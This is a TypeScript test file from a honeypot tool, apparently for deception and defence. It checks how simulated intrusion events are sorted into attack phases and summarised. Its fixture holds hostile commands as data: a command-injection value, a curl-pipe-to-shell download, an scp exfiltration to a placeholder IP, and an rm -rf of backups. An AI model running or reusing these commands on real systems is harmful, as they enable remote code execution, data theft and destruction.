// SPDX-License-Identifier: AGPL-3.0-only
import { describe, expect, it } from 'vitest';
import { faseDe, pelicula, FASES, type EventoPelicula } from './pelicula';

let t = Date.parse('2026-12-01T10:00:00Z');
function ev(
	modulo: string,
	accion: string,
	detalle: Record<string, unknown>,
	alerta?: string
): EventoPelicula {
	t += 60_000;
	return {
		cuando: new Date(t).toISOString(),
		trampa: { id: `t-${modulo}`, modulo },
		accion,
		severidad: 'critica',
		detalle,
		alerta: alerta ?? null
	};
}

/* Una intrusión entera por las trampas de dejar actuar. */
function intrusion(): EventoPelicula[] {
	return [
		ev('web-vulnerable', 'lectura', { eventid: 'web-vulnerable.escaneo', ruta: '/' }),
		ev('web-vulnerable', 'lectura', { eventid: 'web-vulnerable.escaneo', ruta: '/wp-login.php' }),
		ev('web-vulnerable', 'descarga', { eventid: 'web-vulnerable.configuracion', ruta: '/.env' }),
		ev('web-vulnerable', 'comando', {
			eventid: 'web-vulnerable.explotacion',
			resultado: 'command-injection',
			detalle: '1;id'
		}),
		ev('web-vulnerable', 'comando', {
			eventid: 'web-vulnerable.shell',
			orden: 'id',
			resultado: 'discovery'
		}),
		ev('web-vulnerable', 'comando', {
			eventid: 'web-vulnerable.shell',
			orden: 'curl http://198.51.100.7/x.sh|sh',
			resultado: 'download',
			destino: 'http://198.51.100.7/x.sh'
		}),
		ev(
			'cowrie',
			'autenticacion',
			{ eventid: 'cowrie.login.success', username: 'jgarcia', password: '***' },
			'Chain step 1: used an access…'
		),
		ev('cowrie', 'comando', {
			eventid: 'cowrie.sugardaddy.escalada',
			tecnica: 'sudo-gtfobins',
			resultado: 'root'
		}),
		ev('cowrie', 'comando', {
			eventid: 'cowrie.sugardaddy.joya',
			resultado: 'access',
			input: 'ls /srv/backups'
		}),
		ev('cowrie', 'comando', {
			eventid: 'cowrie.sugardaddy.joya',
			resultado: 'exfiltration',
			input: 'scp /srv/backups/crm.sql loot@203.0.113.9:/d/',
			destino: '203.0.113.9'
		}),
		ev('cowrie', 'comando', {
			eventid: 'cowrie.sugardaddy.joya',
			resultado: 'ransomware',
			input: 'rm -rf /srv/backups'
		}),
		ev('cowrie', 'otra', { eventid: 'cowrie.session.closed' })
	];
}

describe('la película del ataque', () => {
	it('pone cada evento en su fase', () => {
		const fases = intrusion().map(faseDe);
		expect(fases).toEqual([
			'recon',
			'recon',
			'credenciales',
			'acceso',
			'descubrimiento',
			'control',
			'lateral',
			'escalada',
			'recogida',
			'exfiltracion',
			'impacto',
			null
		]);
	});

	it('la joya de la web vulnerable va en las mismas fases que la de Cowrie', () => {
		const j = (resultado: string) =>
			faseDe(ev('web-vulnerable', 'comando', { eventid: 'web-vulnerable.joya', resultado }));
		expect([j('access'), j('exfiltration'), j('ransomware')]).toEqual([
			'recogida',
			'exfiltracion',
			'impacto'
		]);
	});

	it('la joya de WebDAV y del NAS (cualquier <trampa>.joya) va en las mismas fases', () => {
		for (const t of ['webdav', 'nas']) {
			const j = (resultado: string) =>
				faseDe(ev(t, 'comando', { eventid: `${t}.joya`, resultado }));
			expect([j('access'), j('exfiltration'), j('ransomware')]).toEqual([
				'recogida',
				'exfiltracion',
				'impacto'
			]);
		}
	});

	it('cuenta la profundidad de la cadena y los secretos marcados', () => {
		const p = pelicula([
			{
				...ev('login-web', 'autenticacion', { eventid: 'web.login.cebo' }),
				alerta: 'Chain step 2: used an access…'
			},
			{
				...ev('git', 'autenticacion', { eventid: 'git.auth' }),
				alerta: 'Used a bait secret handed out by the decoy "Portal" to 203.0.113.9 (first seen …)'
			}
		]);
		expect(p.cadena).toBe(2);
		expect(p.secretos).toHaveLength(1);
		expect(p.secretos[0]).toContain('"Portal"');
		expect(pelicula([ev('cowrie', 'conexion', { eventid: 'cowrie.session.connect' })]).cadena).toBe(
			0
		);
	});

	it('junta los seguidos de la misma fase en una escena', () => {
		const p = pelicula(intrusion());
		expect(p.escenas[0]).toMatchObject({ n: 2, fase: { id: 'recon' } });
		expect(p.escenas[0].ejemplos).toEqual(['/', '/wp-login.php']);
		expect(p.escenas.map((e) => e.fase.id)).not.toContain(undefined);
	});

	it('dice hasta dónde llegó y lo cuenta en llano', () => {
		const p = pelicula(intrusion());
		expect(p.hastaDonde?.id).toBe('impacto');
		expect(p.alcanzadas[0]).toBe('recon');
		expect(p.resumen[0]).toBe('Got as far as: Impact.');
		const todo = p.resumen.join('\n');
		expect(todo).toContain('Got in (1×), first with: 1;id.');
		expect(todo).toContain('Became root on the simulated system (sudo-gtfobins)');
		expect(todo).toContain('Moved to 1 more decoy');
		expect(todo).toContain('Took the crown jewel');
		expect(todo).toContain('Prepared a ransomware attack: rm -rf /srv/backups');
		expect(p.destinos).toEqual(['http://198.51.100.7/x.sh', '203.0.113.9']);
		expect(todo).toContain('Attacker infrastructure seen: http://198.51.100.7/x.sh, 203.0.113.9');
	});

	it('no enseña contraseñas, solo el usuario', () => {
		const p = pelicula(intrusion());
		const ejemplos = p.escenas.flatMap((e) => e.ejemplos).join('\n');
		expect(ejemplos).toContain('user jgarcia');
		expect(ejemplos).not.toContain('***');
	});

	it('las fases van en el orden de una intrusión, con su táctica', () => {
		expect(FASES[0].tactica).toBe('TA0043');
		expect(FASES.at(-1)?.id).toBe('impacto');
	});

	it('sin eventos, sin película; y con muchísimas escenas, se recorta', () => {
		expect(pelicula([]).hastaDonde).toBeNull();
		const muchos: EventoPelicula[] = [];
		for (let i = 0; i < 400; i++)
			muchos.push(
				i % 2
					? ev('cowrie', 'comando', { eventid: 'cowrie.command.input', input: `c${i}` })
					: ev('cowrie', 'autenticacion', { eventid: 'cowrie.login.failed', username: 'root' })
			);
		const p = pelicula(muchos);
		expect(p.escenas.length).toBeLessThanOrEqual(60);
		expect(p.escenas.reduce((a, e) => a + e.n, 0)).toBe(400);
	});
});
